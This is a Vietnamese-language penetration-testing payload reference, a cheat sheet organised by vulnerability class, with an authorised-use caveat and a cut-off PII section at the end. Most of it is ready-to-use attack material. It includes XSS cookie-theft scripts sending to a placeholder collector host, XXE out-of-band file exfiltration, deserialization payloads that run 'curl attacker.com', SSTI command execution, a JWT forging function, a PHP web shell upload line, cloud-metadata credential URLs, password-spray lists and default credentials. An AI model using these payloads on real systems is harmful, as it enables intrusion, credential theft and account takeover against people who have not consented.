<a id="security-payload-arsenal"></a>

# Bộ payload tra cứu theo nhóm lỗi

Payload là đầu vào được thiết kế để kiểm tra một giả thuyết bảo mật. Tài liệu này gom các mẫu theo nhóm lỗi để tiện tra cứu. **Một payload làm phản hồi thay đổi mới chỉ tạo manh mối; cần đối chứng và tác động thực tế để kết luận có lỗ hổng.**

> Chỉ dùng trên hệ thống của bạn hoặc khi có sự cho phép rõ ràng bằng văn bản. Những địa chỉ như `TARGET`, `COLLAB`, `attacker.com` là chỗ giữ mẫu cần thay bằng mục tiêu/kênh đánh dấu được phép dùng. Mã và chuỗi payload được giữ theo bản gốc để không đổi cú pháp.

<a id="xss-payloads"></a>

## XSS — đầu vào trở thành mã chạy trong trình duyệt

Chọn mẫu đúng nơi dữ liệu được đưa vào: văn bản HTML, thuộc tính, chuỗi JavaScript hay DOM. Chuỗi xuất hiện nguyên văn trên trang chưa đủ chứng minh XSS; phải xác nhận trình duyệt thực thi trong ngữ cảnh liên quan.

<a id="basic"></a>

### Mẫu cơ bản

```html
<script>alert(document.domain)</script>
<img src=x onerror=alert(1)>
<svg onload=alert(1)>
<body onload=alert(1)>
<iframe srcdoc="<script>alert(1)</script>">
<details open ontoggle=alert(1)>
<input autofocus onfocus=alert(1)>
<video src=1 onerror=alert(1)>
<audio src=1 onerror=alert(1)>
```

<a id="waf-bypass"></a>

### Biến thể kiểm tra bộ lọc/WAF

```html
<ScRiPt>alert(1)</ScRiPt>
<img src=x oNeRrOr=alert(1)>
<svg/onload=alert(1)>
<math><mtext></p><img src=1 onerror=alert(1)>
<img src="x" onerror="&#97;&#108;&#101;&#114;&#116;(1)">
<img src=x onerror=eval(atob('YWxlcnQoMSk='))>
<script>eval('\x61\x6c\x65\x72\x74\x281\x29')</script>
<script>alert`1`</script>
%3Cscript%3Ealert(1)%3C/script%3E
\u003cscript\u003ealert(1)\u003c/script\u003e
```

<a id="context-escapes"></a>

### Thoát khỏi ngữ cảnh đang chứa dữ liệu

```html
<!-- Ngữ cảnh thuộc tính HTML. -->
" onmouseover="alert(1)
' onmouseover='alert(1)
" onfocus="alert(1)" autofocus="

<!-- Ngữ cảnh chuỗi JavaScript. -->
';alert(1)//
\';alert(1)//
</script><script>alert(1)</script>

<!-- Ngữ cảnh URL. -->
javascript:alert(1)
JaVaScRiPt:alert(1)
javascript&#x3A;alert(1)
data:text/html,<script>alert(1)</script>
```

<a id="dom-based"></a>

### Nguồn đầu vào và xử lý trong DOM

```javascript
#<img src=x onerror=alert(1)>
#javascript:alert(1)
#';alert(1)//
?__proto__[innerHTML]=<img src=1 onerror=alert(1)>
```

<a id="data-exfiltration"></a>

### Minh họa tác động lấy dữ liệu ra ngoài

Các ví dụ dưới thể hiện luồng dữ liệu qua script. Khi chứng minh lỗi, dùng dữ liệu đánh dấu của tài khoản kiểm thử để nhận biết chính xác dữ liệu đã đi đâu.

```javascript
<script>fetch('https://COLLAB/?c='+document.cookie)</script>
<img src=x onerror="this.src='https://COLLAB/?c='+document.cookie">
<script>new Image().src='https://COLLAB/?'+document.cookie</script>
```

<a id="sql-injection"></a>

## SQL injection — dữ liệu làm thay đổi câu truy vấn

<a id="detection"></a>

### Dấu hiệu ban đầu

```
'
"
`
')
"))
' OR '1'='1
' OR 1=1--
' OR 1=1#
" OR "1"="1
; SELECT SLEEP(5)--
' AND 1=1-- (true)
' AND 1=2-- (false)
```

<a id="auth-bypass"></a>

### Kiểm tra điều kiện đăng nhập bị thay đổi

```
' OR '1'='1
' OR '1'='1'--
') OR ('1'='1
admin' --
admin' #
' OR 'x'='x'--
```

<a id="union-based-mysql"></a>

### UNION trong MySQL

```sql
' UNION SELECT NULL--
' UNION SELECT NULL,NULL--
' UNION SELECT 1,user(),version()--
' UNION SELECT 1,2,group_concat(table_name) FROM information_schema.tables WHERE table_schema=database()--
' UNION SELECT 1,2,group_concat(column_name) FROM information_schema.columns WHERE table_name='users'--
' UNION SELECT 1,2,group_concat(username,':',password) FROM users--
```

<a id="blind-boolean"></a>

### Blind dựa vào điều kiện đúng/sai

So sánh hai đầu vào đối chứng, chỉ thay một điều kiện; không kết luận từ một lỗi HTTP riêng lẻ.

```sql
' AND SUBSTRING(database(),1,1)='a'--
' AND (SELECT COUNT(*) FROM users)>0--
```

<a id="time-based"></a>

### Blind dựa vào thời gian

```sql
' AND SLEEP(5)--                    (MySQL)
'; SELECT pg_sleep(5)--             (PostgreSQL)
'; WAITFOR DELAY '0:0:5'--          (MSSQL)
1 AND 1=1 AND SLEEP(5)              (no quotes)
```

<a id="error-based-mysql"></a>

### Dữ liệu xuất hiện trong thông báo lỗi MySQL

```sql
' AND EXTRACTVALUE(1,CONCAT(0x7e,(SELECT version())))--
' AND (SELECT 1 FROM(SELECT COUNT(*),CONCAT((SELECT database()),0x3a,FLOOR(RAND(0)*2))x FROM information_schema.tables GROUP BY x)a)--
```

<a id="waf-bypass-1"></a>

### Biến thể kiểm tra bộ lọc/WAF

```sql
' /*!UNION*/ /*!SELECT*/ NULL--
'UNION%23comment%0ASELECT--
' UNION%0ASELECT--
' UNION(SELECT 1,user(),3)--
```

<a id="nosql-injection-mongodb"></a>

## NoSQL injection trong MongoDB

Kiểm tra ứng dụng có nhận toán tử truy vấn từ dữ liệu người dùng thay vì coi đó là giá trị thông thường hay không.

<a id="json-body"></a>

### Body JSON

```json
{"username": {"$gt": ""}, "password": {"$gt": ""}}
{"username": {"$ne": null}, "password": {"$ne": null}}
{"username": {"$exists": true}, "password": {"$exists": true}}
{"$where": "this.username == 'admin'"}
{"username": {"$regex": "^admin"}}
```

<a id="url-params"></a>

### Tham số URL

```
?username[$gt]=&password[$gt]=
?username[$ne]=invalid&password[$ne]=invalid
?username[$regex]=^admin&password[$gt]=
```

<a id="ssrf-payloads"></a>

## SSRF — buộc máy chủ gửi yêu cầu tới địa chỉ khác

Những địa chỉ dưới là nhóm đích để phân loại tác động, không phải danh sách mặc nhiên được phép quét. Tín hiệu callback hoặc phản hồi cần chứng minh request xuất phát từ máy chủ, thay vì từ trình duyệt hay máy kiểm thử.

<a id="cloud-metadata"></a>

### Dịch vụ metadata của cloud

```
http://169.254.169.254/latest/meta-data/                         (AWS)
http://169.254.169.254/latest/meta-data/iam/security-credentials/
http://169.254.170.2/v2/credentials/                            (AWS ECS)
http://metadata.google.internal/computeMetadata/v1/             (GCP)
http://metadata.google.internal/computeMetadata/v1/instance/service-accounts/default/token
http://100.100.100.200/latest/meta-data/                        (Alibaba)
http://169.254.169.254/metadata/v1/                             (DigitalOcean)
http://169.254.169.254/metadata/instance?api-version=2021-02-01 (Azure)
```

<a id="internal-services"></a>

### Dịch vụ trong mạng nội bộ

```
http://127.0.0.1:22/     (SSH)
http://127.0.0.1:3306/   (MySQL)
http://127.0.0.1:6379/   (Redis)
http://127.0.0.1:11211/  (Memcached)
http://127.0.0.1:8080/   (App server)
http://127.0.0.1:9200/   (Elasticsearch)
http://127.0.0.1:27017/  (MongoDB)
```

<a id="ip-bypass"></a>

### Các cách biểu diễn IP để kiểm tra bộ lọc

```
http://2130706433/         (decimal)
http://0x7f000001/         (hex)
http://0177.0.0.1/         (octal)
http://127.1/              (short)
http://[::1]/              (IPv6)
http://[::ffff:127.0.0.1]/
http://①②⑦.⓪.⓪.①/
```

<a id="protocol-bypass"></a>

### Các giao thức khác HTTP

```
file:///etc/passwd
dict://127.0.0.1:6379/info
gopher://127.0.0.1:6379/_INFO%0d%0a
ftp://127.0.0.1/
```

<a id="ssti-server-side-template-injection"></a>

## SSTI — đầu vào bị template engine xử lý như biểu thức

<a id="detection-all-engines"></a>

### Phép tính nhận diện engine

```
{{7*7}}          → 49 (Jinja2, Twig)
${7*7}           → 49 (FreeMarker)
<%= 7*7 %>       → 49 (ERB/Ruby)
#{7*7}           → 49 (Kotlin, Groovy)
*{7*7}           → 49 (Thymeleaf)
{{7*'7'}}        → 7777777 (Twig) vs 49 (Jinja2)
${{<%[%'"}}%\.   (polyglot detection)
```

<a id="jinja2-rce"></a>

### Ví dụ thực thi lệnh qua Jinja2

```python
{{config.__class__.__init__.__globals__['os'].popen('id').read()}}
{{''.__class__.__mro__[1].__subclasses__()[396]('id',shell=True,stdout=-1).communicate()[0].strip()}}
```

<a id="freemarker-rce"></a>

### Ví dụ FreeMarker

```
<#assign ex="freemarker.template.utility.Execute"?new()>${ex("id")}
```

<a id="twig"></a>

### Ví dụ Twig

```
{{["id"]|map("system")|join}}
```

<a id="xxe-xml-external-entity"></a>

## XXE — XML parser đọc thực thể bên ngoài

<a id="basic-1"></a>

### Đọc tệp

```xml
<?xml version="1.0"?>
<!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]>
<root>&xxe;</root>
```

<a id="ssrf-via-xxe"></a>

### Tạo SSRF qua XXE

```xml
<?xml version="1.0"?>
<!DOCTYPE foo [<!ENTITY xxe SYSTEM "http://169.254.169.254/latest/meta-data/">]>
<root>&xxe;</root>
```

<a id="blind-xxe-oob"></a>

### XXE không trả kết quả trực tiếp: xác nhận qua kênh ngoài

```xml
<?xml version="1.0"?>
<!DOCTYPE foo [<!ENTITY % xxe SYSTEM "http://COLLAB/evil.dtd"> %xxe;]>
<root>test</root>
```

Nội dung mẫu cho tệp `evil.dtd`:

```xml
<!ENTITY % file SYSTEM "file:///etc/passwd">
<!ENTITY % eval "<!ENTITY &#x25; exfil SYSTEM 'http://COLLAB/?f=%file;'>">
%eval; %exfil;
```

<a id="svg-xxe"></a>

### XXE trong SVG

```xml
<?xml version="1.0" standalone="yes"?>
<!DOCTYPE test [ <!ENTITY xxe SYSTEM "file:///etc/passwd"> ]>
<svg width="128px" height="128px" xmlns="http://www.w3.org/2000/svg">
  <text font-size="16" x="0" y="16">&xxe;</text>
</svg>
```

<a id="command-injection"></a>

## Command injection — đầu vào lọt vào lệnh hệ điều hành

<a id="detection-1"></a>

### Mẫu nhận diện

```
; id
| id
|| id
& id
&& id
`id`
$(id)
; sleep 5
| sleep 5
%0aid
%0awhoami
```

<a id="bypass"></a>

### Biến thể khi bị lọc ký tự

```bash
# Biến thể xử lý khoảng trắng.
{cat,/etc/passwd}
cat${IFS}/etc/passwd
cat</etc/passwd

# Biến thể dấu nháy.
c'a't /etc/passwd
c"a"t /etc/passwd

# Đối chiếu bộ lọc blacklist.
w'h'o'am'i
/u??/b??/id
/???/???/id
```

<a id="path-traversal"></a>

## Path traversal — đi ra ngoài thư mục dự kiến

<a id="basic-2"></a>

### Mẫu cơ bản và mã hóa URL

```
../../../etc/passwd
..%2f..%2f..%2fetc%2fpasswd
..%252f..%252f..%252fetc%252fpasswd
....//....//....//etc/passwd
..%c0%af..%c0%af..%c0%afetc/passwd
```

<a id="windows"></a>

### Đường dẫn Windows

```
..\..\..\windows\win.ini
..%5c..%5c..%5cwindows%5cwin.ini
```

<a id="null-byte-old-php"></a>

### Null byte trong PHP đời cũ

```
../../../etc/passwd%00.jpg
```

<a id="open-redirect"></a>

## Open redirect — điều hướng tới đích do người dùng chọn

Mẫu này kiểm tra cách parser hiểu đích chuyển hướng. Đánh giá tiếp đích cuối và khả năng nối với luồng xác thực; không tự suy ra chiếm tài khoản chỉ vì chuyển hướng được.

```
//evil.com
///evil.com
https://evil.com
https:evil.com
https://TARGET@evil.com
https://evil.com#TARGET
https://evil.com\.TARGET.com
%2F%2Fevil.com
javascript:window.location='https://evil.com'
```

<a id="jwt-attacks"></a>

## Kiểm tra JWT

<a id="algorithm-none"></a>

### Thuật toán `none`

```
eyJhbGciOiJub25lIiwidHlwIjoiSldUIn0.PAYLOAD.
```

<a id="weak-secret-brute-force"></a>

### Dò secret yếu

Các secret phổ biến được bản gốc dùng làm ví dụ: `secret`, `password`, `123456`, `jwt_secret`, `your-256-bit-secret`.

```bash
hashcat -a 0 -m 16500 token.jwt /usr/share/wordlists/rockyou.txt
```

<a id="kid-injection"></a>

### Chèn dữ liệu vào `kid`

```json
{"kid": "../../dev/null"}
{"kid": "' UNION SELECT 'attacker_secret'--"}
```

<a id="hasura-jwt-forgery-hs512"></a>

### Mẫu tạo JWT Hasura dùng HS512

```javascript
const crypto = require('crypto');
function base64url(d) { return Buffer.from(d).toString('base64').replace(/\+/g,'-').replace(/\//g,'_').replace(/=/g,''); }
function forgeJWT(secret, role, claims={}) {
  const h = base64url(JSON.stringify({alg:'HS512',typ:'JWT'}));
  const p = base64url(JSON.stringify({
    sub: claims.sub || 'forged',
    iat: Math.floor(Date.now()/1000), exp: Math.floor(Date.now()/1000)+3600,
    'https://hasura.io/jwt/claims': {
      'x-hasura-allowed-roles': [role], 'x-hasura-default-role': role, ...claims.hasura
    }
  }));
  const s = base64url(crypto.createHmac('sha512',secret).update(`${h}.${p}`).digest());
  return `${h}.${p}.${s}`;
}
```

<a id="prototype-pollution"></a>

## Prototype pollution — sửa thuộc tính nguyên mẫu JavaScript

<a id="detection-2"></a>

### Phát hiện thuộc tính bị đưa vào prototype

```
?__proto__[test]=polluted
?constructor[prototype][test]=polluted
```

<a id="xss-gadgets"></a>

### Mã sử dụng thuộc tính đó có thể tạo XSS

```javascript
Object.prototype.innerHTML = '<img src=x onerror=alert(1)>'
Object.prototype.srcdoc = '<img src=x onerror=alert(1)>'
```

<a id="csrf-bypass"></a>

## Kiểm tra cơ chế chống CSRF

<a id="origin-null-sandboxed-iframe"></a>

### `Origin: null` từ iframe sandbox

```html
<iframe sandbox="allow-scripts allow-forms" srcdoc="
  <form method='POST' action='https://TARGET/'>
    <input name='field' value='payload'>
  </form>
  <script>document.forms[0].submit()</script>
"></iframe>
```

<a id="samesitelax-bypass"></a>

### Hành vi của `SameSite=Lax`

```html
<!-- GET do điều hướng từ site khác có thể mang cookie theo chính sách phiên của browser. -->
<script>window.location = 'https://TARGET/action?param=value'</script>
```

<a id="nextjs-server-actions"></a>

### Next.js Server Actions

```bash
curl -s https://TARGET/ | grep -oE '\$ACTION_ID_[a-f0-9]+'
curl -X POST https://TARGET/ -H "Content-Type: multipart/form-data; boundary=----x" -H "Origin: null" \
  --data-binary $'------x\r\nContent-Disposition: form-data; name="$ACTION_ID_HASH"\r\n\r\n\r\n------x--'
```

<a id="graphql-payloads"></a>

## Payload GraphQL

<a id="introspection"></a>

### Đọc schema bằng introspection

```graphql
{ __schema { types { name fields { name type { name } } } } }
```

<a id="introspection-bypass"></a>

### Biến thể kiểm tra chặn introspection

```graphql
{ __schema\n{ types { name } } }
{ __schema\t{ types { name } } }
```

<a id="batching-rate-limit--2fa-brute-force"></a>

### Gộp nhiều phép thử vào một request

Kiểm tra bộ giới hạn áp dụng theo request hay theo từng thao tác bên trong, đặc biệt với OTP/xác thực.

```json
[{"query":"mutation{login(otp:\"0000\")}"},{"query":"mutation{login(otp:\"0001\")}"}]
```

<a id="alias-batching"></a>

### Gộp bằng alias

```graphql
{ a1: user(id:1){email} a2: user(id:2){email} a3: user(id:3){email} }
```

<a id="idor"></a>

### IDOR trên đối tượng của tài khoản khác

```graphql
mutation { updateEmail(userId: "VICTIM_ID", email: "attacker@evil.com") { success } }
```

<a id="http-request-smuggling"></a>

## HTTP request smuggling — các tầng hiểu ranh giới request khác nhau

<a id="clte"></a>

### CL.TE: phía trước dùng Content-Length, phía sau dùng Transfer-Encoding

```http
POST / HTTP/1.1
Host: TARGET
Content-Length: 6
Transfer-Encoding: chunked

0

G
```

<a id="tecl"></a>

### TE.CL: phía trước dùng Transfer-Encoding, phía sau dùng Content-Length

```http
POST / HTTP/1.1
Host: TARGET
Content-Length: 3
Transfer-Encoding: chunked

8
SMUGGLED
0

```

<a id="te-obfuscation"></a>

### Biến thể header Transfer-Encoding

```
Transfer-Encoding: xchunked
Transfer-Encoding: chunked
Transfer-Encoding:[tab]chunked
[space]Transfer-Encoding: chunked
```

<a id="web-cache-poisoning"></a>

## Web cache: dữ liệu nào được lưu và trả lại cho ai

<a id="x-forwarded-host-injection"></a>

### Chèn host qua `X-Forwarded-Host`

```bash
curl -H "X-Forwarded-Host: evil.com" https://TARGET/page
```

<a id="cache-deception"></a>

### Cache deception: nội dung riêng bị hiểu nhầm là tài nguyên tĩnh

```
https://TARGET/account/settings.js
https://TARGET/account;.js
https://TARGET/account%3B.js
```

<a id="unkeyed-header-injection"></a>

### Header ảnh hưởng phản hồi nhưng không nằm trong khóa cache

```
X-Forwarded-For: "><script>alert(1)</script>
X-Original-URL: /admin
```

<a id="race-condition"></a>

## Race condition — nhiều thao tác vượt kiểm tra khi chạy đồng thời

<a id="shell-curl-parallel"></a>

### Gửi song song bằng curl

```bash
seq 20 | xargs -P 20 -I {} curl -s -X POST https://TARGET/redeem \
  -H "Authorization: Bearer $TOKEN" -d 'code=PROMO10' &
wait
```

<a id="toctou-targets"></a>

### Những thao tác có khoảng hở giữa kiểm tra và sử dụng (TOCTOU)

```
POST /api/cart/coupon         (áp dụng mã giảm giá)
POST /api/gift-card/redeem    (đổi thẻ quà tặng)
POST /api/transfer            (chuyển tiền)
POST /api/vote                (tăng bộ đếm biểu quyết)
POST /api/otp/verify          (thử OTP bằng nhiều yêu cầu cạnh tranh)
```

<a id="oidc-attack-payloads"></a>

## Kiểm tra luồng OIDC

<a id="cross-origin-token-exchange-cors-wildcard"></a>

### Đổi token từ origin khác khi CORS quá rộng

```javascript
const res = await fetch('https://TARGET/api/v1/oidc/token', {
  method: 'POST',
  headers: {'Content-Type': 'application/x-www-form-urlencoded'},
  body: new URLSearchParams({
    grant_type: 'authorization_code', code: 'STOLEN_CODE',
    client_id: 'app_TARGET', client_secret: 'SECRET',
    redirect_uri: 'https://app.com/callback'
  })
});
```

<a id="open-redirect-in-login"></a>

### Open redirect trong đăng nhập

```
https://TARGET/api/auth/login?returnTo=https://evil.com/phish
https://TARGET/api/auth/login?returnTo=//evil.com
```

<a id="host-header-injection"></a>

### Chèn host vào luồng xác thực

```bash
curl -H "X-Forwarded-Host: evil.com" -H "X-Forwarded-Proto: https" https://TARGET/api/login-callback
```

<a id="timing-side-channel"></a>

## Rò rỉ thông tin qua thời gian xử lý

<a id="detect-unsafe-comparison"></a>

### Tìm phép so sánh có thể dừng sớm

```bash
grep -rn "\.digest(" --include="*.ts" --include="*.js" -A 3 | grep "==="
grep -rn "timingSafeEqual" --include="*.ts"
```

<a id="local-timing-measurement"></a>

### Đo thời gian cục bộ

Ví dụ giúp so sánh cách thực hiện phép so sánh. Chênh lệch qua mạng cần nhiều lần đo và đối chứng để loại ảnh hưởng độ trễ.

```javascript
const {performance} = require('perf_hooks');
function measure(fn, a, b, n=500000) {
  for(let i=0;i<10000;i++) fn(a,b);
  const s=performance.now(); for(let i=0;i<n;i++) fn(a,b); return (performance.now()-s)/n;
}
const t='a1b2c3d4e5f6a7b8c9d0e1f2a3b4c5d6e7f8a9b0c1d2e3f4a5b6c7d8e9f0a1b2';
console.log('0 match:', measure((a,b)=>a===b, t, '0'.repeat(64)));
console.log('full:', measure((a,b)=>a===b, t, t));
```

<a id="crlf-injection"></a>

## CRLF injection — chèn ký tự xuống dòng vào giao thức

```
%0d%0aHeader: injected
%0aHeader: injected
%23%0dHeader: injected
```

<a id="ldap-injection"></a>

## LDAP injection

```
*
)(uid=*))(|(uid=*
*))(|(password=*
*))%00
admin)(&)
```

<a id="file-upload-bypass"></a>

## Kiểm tra tải tệp

<a id="extension-bypass"></a>

### Biến thể phần mở rộng

```
.php .php3 .php4 .php5 .phtml .phar .shtml
.asp .aspx .ashx .cer
.jsp .jspx .jspf
file.php.jpg
file.php%00.jpg
```

<a id="content-type-bypass"></a>

### Nội dung tệp không trùng `Content-Type` khai báo

```
Content-Type: image/jpeg (nhưng tên tệp có đuôi .php)
GIF89a; <?php system($_GET['cmd']); ?>
```

<a id="mass-assignment"></a>

## Mass assignment — gửi thêm trường mà người dùng không được sửa

<a id="common-payloads"></a>

### Các trường thường cần kiểm tra

```json
{"username":"user","email":"u@e.com","isAdmin":true}
{"username":"user","role":"admin"}
{"price":0.01,"discount":100}
{"plan":"enterprise","trial_days":9999}
{"user_id":1,"account_id":VICTIM_ID}
```

<a id="where-to-find"></a>

### Tìm ở đâu

- Form đăng ký: thử xem server có nhận thêm `role`, `isAdmin`, `admin`, `is_staff` hay không.
- Sửa hồ sơ: kiểm tra trường nhạy cảm như `credits`, `balance`, `plan`.
- API PUT/PATCH: đối chiếu trường được phép với trường ngoài tài liệu.
- Chú ý cách bind dữ liệu trong Rails, Django, Laravel và Spring Boot.

<a id="insecure-deserialization"></a>

## Deserialization không an toàn

<a id="identify-serialized-data"></a>

### Nhận diện dữ liệu đã serialize

| Loại | Byte đầu dạng hex | Tiền tố Base64 |
|---|---|---|
| Java | `AC ED` | `rO` |
| PHP | `4F 3A` | `Tz` |
| Python Pickle | `80 04 95` | `gASV` |
| Ruby Marshal | `04 08` | `BAgK` |
| .NET BinaryFormatter | `FF 01` | `/w` |

<a id="exploitation-tools"></a>

### Công cụ tạo phép thử

```bash
# Ví dụ Java dùng ysoserial.
java -jar ysoserial.jar CommonsCollections6 "curl attacker.com/$(id | base64)" | base64
java -jar ysoserial.jar URLDNS http://attacker.com  # Chỉ dùng nhận diện, chưa phải bằng chứng tác động.

# Ví dụ PHP dùng phpggc.
phpggc Laravel/RCE1 system "id"

# Giải tuần tự pickle Python có thể chạy mã khi đầu vào không đáng tin.
python3 -c "
import pickle, os, base64
class RCE:
    def __reduce__(self): return (os.system, ('curl attacker.com',))
print(base64.b64encode(pickle.dumps(RCE())).decode())
"
```

<a id="saml-attacks"></a>

## Kiểm tra SAML

<a id="signature-stripping"></a>

### Xóa phần chữ ký

```xml
<!-- Ví dụ thử bỏ phần ds:Signature và đổi NameID trong assertion để kiểm verifier, không tự chứng minh đăng nhập thành công. -->
<saml2:NameID>admin</saml2:NameID>
```

<a id="xml-comment-injection-cve-2017-11427-30"></a>

### Chèn comment XML, CVE-2017-11427-30

```xml
<saml2:NameID>user@target.com<!--.evil.com--></saml2:NameID>
<!-- Nếu parser bỏ comment, tên được hiểu lại thành user@target.com theo ví dụ. -->
```

<a id="xxe-in-saml"></a>

### XXE trong SAML

```xml
<?xml version="1.0"?>
<!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]>
<samlp:Response>...<saml:NameID>&xxe;</saml:NameID></samlp:Response>
```

<a id="xml-signature-wrapping-xsw-variants"></a>

### Các biến thể XML Signature Wrapping (XSW)

Điểm cần kiểm tra là ứng dụng có dùng đúng phần tử đã được xác thực chữ ký hay dùng một bản sao khác do người gửi chèn vào.

| Biến thể | Cấu trúc |
|---|---|
| XSW1 | Thêm bản sao Response không ký ở **sau** chữ ký hiện có |
| XSW2 | Chèn bản sao Response không ký ở **trước** chữ ký hiện có |
| XSW3 | Chèn Assertion không ký trước Assertion hợp lệ đã ký |
| XSW4 | Đặt Assertion không ký bên trong Assertion hợp lệ |
| XSW7 | Thêm `<Extensions>` chứa bản sao Assertion không ký |
| XSW8 | Thêm `<Object>` chứa Assertion gốc nhưng bỏ chữ ký |

<a id="xs-leaks-cross-site-information-leaks"></a>

## XS-Leaks — suy ra thông tin từ tài nguyên của website khác

Không cần đọc trực tiếp nội dung trang: khác biệt về thời gian, tải thành công/thất bại hoặc kích thước có thể làm lộ một trạng thái. “Oracle” trong phần này là **tín hiệu quan sát được để phân biệt hai khả năng**, không phải dịch vụ cấp giá của DeFi.

<a id="xs-search-boolean-oracle"></a>

### XS-Search: phân biệt điều kiện đúng/sai

```javascript
let win = window.open('https://target.com/search?q=GUESS');
setTimeout(() => {
  if (win.length > 0) {
    fetch('https://attacker.com/?hit='+encodeURIComponent('GUESS'));
  }
  win.close();
}, 1000);
```

<a id="timing-oracle"></a>

### Phân biệt qua thời gian

```javascript
let start = performance.now();
let img = new Image();
img.onload = img.onerror = () => {
  let delta = performance.now() - start;
  fetch('https://attacker.com/?t='+delta);
};
img.src = 'https://target.com/api/profile?id=VICTIM';
```

<a id="error-oracle-status-code-leak"></a>

### Phân biệt qua lỗi hoặc trạng thái tải

```javascript
let s = document.createElement('script');
s.onerror = () => fetch('https://attacker.com/?status=error');
s.onload = () => fetch('https://attacker.com/?status=success');
s.src = 'https://target.com/api/secret';
document.head.appendChild(s);
```

<a id="oracle-quick-reference"></a>

### Bảng tín hiệu tra cứu nhanh

| Tín hiệu | Thông tin có thể suy ra trong điều kiện phù hợp |
|---|---|
| Số frame (`win.length`) | Số iframe có thể khác theo trạng thái người dùng/kết quả tìm kiếm |
| `onload`/`onerror` của script | Khác biệt khi tải tài nguyên khác origin; có thể phản ánh trạng thái phản hồi |
| `onload`/`onerror` của `<img>` | Tài nguyên có tồn tại/tải được hay không |
| `transferSize` của Performance API | Khác biệt kích thước phản hồi khi API cho phép quan sát |
| `response.redirected` của Fetch | Có chuyển hướng hay không |
| `history.length` | Dấu hiệu đã có điều hướng JavaScript |

<a id="minikit--webview-event-spoofing"></a>

## Giả mạo sự kiện MiniKit/WebView

Kiểm tra backend có tin sự kiện “thành công” từ client mà không xác minh giao dịch thực hay không.

```javascript
// Giả tín hiệu thanh toán thành công trong dữ liệu thử.
MiniKit.trigger('miniapp-payment', { status:'success', transaction_id:'0xFAKE', reference:'ORDER' });

// Giả tín hiệu xác minh World ID trong dữ liệu thử.
MiniKit.trigger('miniapp-verify-action', {
  status:'success', proof:'0x'+'00'.repeat(256), merkle_root:'0x'+'00'.repeat(32),
  nullifier_hash:'0x'+'ab'.repeat(32), verification_level:'orb'
});

// Giả tín hiệu xác thực ví trong dữ liệu thử.
MiniKit.trigger('miniapp-wallet-auth', {
  status:'success', message:'FAKE_SIWE', signature:'0x'+'00'.repeat(65),
  address:'0xTARGET', version:2
});
```

<a id="encoding-reference"></a>

## Bảng mã hóa ký tự

| Kiểu mã hóa | `<` | `>` | `"` | `'` | `/` |
|---|---|---|---|---|---|
| URL | %3C | %3E | %22 | %27 | %2F |
| URL hai lần | %253C | %253E | %2522 | %2527 | %252F |
| HTML | &lt; | &gt; | &quot; | &#x27; | &#x2F; |
| Unicode | \u003c | \u003e | \u0022 | \u0027 | \u002f |

<a id="fuzzing-—-special-characters-waf-testing"></a>

## Ký tự đặc biệt để kiểm tra cách parser/WAF xử lý

```
' " ` ~ ! @ # $ % ^ & * ( ) - + = { } [ ] | \ : ; < > ? , . /
```

<a id="wordlists"></a>

# Danh sách từ dùng trong kiểm thử

<a id="password-lists"></a>

## Mật khẩu

<a id="top-50-most-common"></a>

### Nhóm mật khẩu phổ biến trong bản gốc

```
123456 password 123456789 12345678 12345 1234567 qwerty abc123 000000
iloveyou 111111 password1 123123 admin letmein welcome monkey dragon
master sunshine princess passw0rd shadow superman password123 qwerty123
admin123 root toor pass test guest user login changeme default
```

<a id="default-service-credentials"></a>

### Thông tin đăng nhập mặc định của dịch vụ

| Dịch vụ | Tên đăng nhập | Mật khẩu |
|---|---|---|
| WordPress/Joomla | admin | admin |
| Tomcat | tomcat | tomcat |
| Jenkins/Grafana | admin | admin |
| MySQL | root | (rỗng)/root |
| PostgreSQL | postgres | postgres |
| MSSQL | sa | (rỗng)/sa |
| Cisco | cisco/admin | cisco/admin |
| Netgear | admin | password |
| Ubiquiti | ubnt | ubnt |

<a id="password-spray-seasonal"></a>

### Mẫu password spray theo mùa

Password spray là thử một số ít mật khẩu trên nhiều tài khoản; phải tuân theo giới hạn tài khoản và tần suất của chương trình.

```
Winter2025! Spring2025! Summer2025! Fall2025!
Password1! Welcome1! Company1! Company@1
January2025! ... December2025!
```

<a id="username-lists"></a>

## Tên đăng nhập

<a id="universal-defaults"></a>

### Tài khoản mặc định thường gặp

```
admin administrator root user test guest demo superuser sysadmin support operator manager service default
```

<a id="database"></a>

### Tài khoản cơ sở dữ liệu

```
root sa postgres oracle mysql dba sysdba mongodb redis
```

<a id="user-enumeration-techniques"></a>

### Nhận diện sự khác nhau giữa tài khoản có thật và không tồn tại

```bash
# Đối chiếu khác biệt kích thước phản hồi.
curl -s -o /dev/null -w "%{http_code} %{size_download}" -X POST https://target.com/login -d "username=admin&password=wrong"

# Tín hiệu phân biệt tài khoản ở luồng quên mật khẩu.
for user in admin root test; do
  response=$(curl -s -X POST https://target.com/forgot-password -d "email=${user}@target.com")
  echo "$user: ${#response} bytes"
done

# Liệt kê bằng ffuf theo phạm vi được phép.
ffuf -u https://target.com/login -X POST -d "username=FUZZ&password=wrong" -w usernames.txt -fs 1234
```

<a id="secret-detection-patterns"></a>

# Mẫu tìm dữ liệu nhạy cảm

<a id="api-keys--tokens"></a>

## Khóa API và token

```regex
# Mẫu AWS access key.
AKIA[0-9A-Z]{16}

# Mẫu secret AWS.
(?i)aws.{0,20}['"][0-9a-zA-Z\/+]{40}['"]

# Mẫu API key Google.
AIza[0-9A-Za-z\-_]{35}

# Mẫu personal access token GitHub.
ghp_[0-9a-zA-Z]{36}

# Mẫu secret Stripe.
sk_live_[0-9a-zA-Z]{24}

# Mẫu token Slack.
xox[baprs]-([0-9a-zA-Z]{10,48})?

# Mẫu khóa SendGrid.
SG\.[a-zA-Z0-9\-_]{22}\.[a-zA-Z0-9\-_]{43}

# Mẫu khóa Shopify.
shpat_[a-fA-F0-9]{32}

# Mẫu tổng quát key=value.
(?i)(api[_-]?key|secret[_-]?key|access[_-]?key|auth[_-]?token)\s*[=:]\s*['"]?([a-zA-Z0-9_\-.]{16,})['"]?

# Mẫu JWT.
eyJ[a-zA-Z0-9_\-]+\.eyJ[a-zA-Z0-9_\-]+\.[a-zA-Z0-9_\-]+
```

<a id="cryptographic-material"></a>

## Vật liệu mật mã, như khóa riêng

```regex
-----BEGIN [A-Z ]*PRIVATE KEY-----
-----BEGIN OPENSSH PRIVATE KEY-----
-----BEGIN CERTIFICATE-----
```

<a id="pii-patterns"></a>

## Mẫu dữ liệu nhận dạng cá nhân (PII)

